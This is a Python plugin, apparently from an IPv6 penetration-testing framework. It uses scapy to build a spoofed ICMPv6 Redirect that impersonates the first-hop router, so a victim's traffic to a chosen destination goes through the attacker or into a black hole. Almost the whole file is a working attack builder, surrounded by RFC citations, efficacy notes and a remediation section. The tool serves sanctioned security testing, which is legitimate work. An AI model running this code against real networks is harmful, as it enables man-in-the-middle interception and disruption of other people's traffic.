"""Spoofed ICMPv6 Redirect (survey 2.2.5).

Root cause: an ICMPv6 Redirect (type 137) tells a host to use a different first hop for
a destination. A host accepts it only from its current first-hop router's link-local
address and with Hop Limit 255 - but an on-link attacker can spoof that source (RFC
3756). The forged Redirect points the victim's traffic for some destination at the
attacker as the new first hop (interception), or at a dead address (black hole).

The Redirect must carry the Target Address (the better first hop = the attacker), the
Destination Address being redirected, the attacker's Target Link-Layer Address, and a
Redirected Header option echoing the triggering packet (RFC 4861 Sec 8).
"""
from __future__ import annotations

from scapy.layers.inet6 import (
    ICMPv6ND_Redirect,
    ICMPv6NDOptDstLLAddr,
    ICMPv6NDOptRedirectedHdr,
    ICMPv6EchoRequest,
    IPv6,
)

from ptjanus6.core import wire
from ptjanus6.core.context import AttackContext
from ptjanus6.core.plugin import AttackPlugin, PluginOption


class Redirect(AttackPlugin):
    id = "nd-redirect"
    name = "Spoofed ICMPv6 Redirect"
    category = "nd"
    aliases = ("redirect", "redir")
    description = (
        "Forge an ICMPv6 Redirect (137) from the router's link-local address to make a "
        "victim send a destination's traffic via the attacker (MITM) or a black hole."
    )
    survey_ref = "2.2.5"
    rfc_refs = ("RFC 3756 Sec 4.1.2", "RFC 4861 Sec 8")
    efficacy = (
        "Only where the victim accepts an ICMPv6 Redirect from the spoofed first-hop router "
        "(RFC 4861 Sec 8) without redirect protection; hosts that ignore Redirects or run ND "
        "inspection are immune; link-local scope."
    )
    severity = "high"
    dangerous = True
    requires_root = True

    def options(self) -> list[PluginOption]:
        return [
            PluginOption("victim", "the host to redirect (its IPv6 address)",
                         default="2001:db8::100"),
            PluginOption("victim-mac", "L2 destination MAC of the victim", default=None),
            PluginOption("router", "router link-local to spoof as the Redirect source",
                         default="fe80::1"),
            PluginOption("destination", "destination address whose next hop is changed",
                         default="2001:db8::200"),
            PluginOption("newhop", "the new first hop to steer to (default: us, link-local)",
                         default=None),
        ]

    def build(self, ctx: AttackContext) -> list:
        victim = ctx.opt("victim", "2001:db8::100")
        router = ctx.opt("router", "fe80::1")
        destination = ctx.opt("destination", "2001:db8::200")
        target = ctx.opt("newhop") or ctx.src_ip   # steer to us by default

        dst_mac = wire.peer_mac(victim, ctx.interface, sending=ctx.mode.sends_packets,
                                explicit=ctx.opt("victim-mac"))
        eth = wire.ether_for(victim, ctx.src_mac, dst_mac=dst_mac)

        # The Redirected Header option echoes (part of) a plausible triggering packet.
        trigger = IPv6(src=victim, dst=destination, hlim=64) / ICMPv6EchoRequest()
        redir = ICMPv6ND_Redirect(tgt=target, dst=destination)
        pkt = (eth / IPv6(src=router, dst=victim, hlim=255) / redir
               / ICMPv6NDOptDstLLAddr(lladdr=ctx.src_mac)
               / ICMPv6NDOptRedirectedHdr(pkt=bytes(trigger)))
        return [pkt]

    def remediation(self) -> str:
        return (
            "Disable acceptance of ICMPv6 Redirects on hosts that do not need them "
            "(net.ipv6.conf.*.accept_redirects=0) and deploy ND inspection/RA-Guard-class "
            "controls on the switch; SEND (RFC 3971) authenticates Redirects."
        )
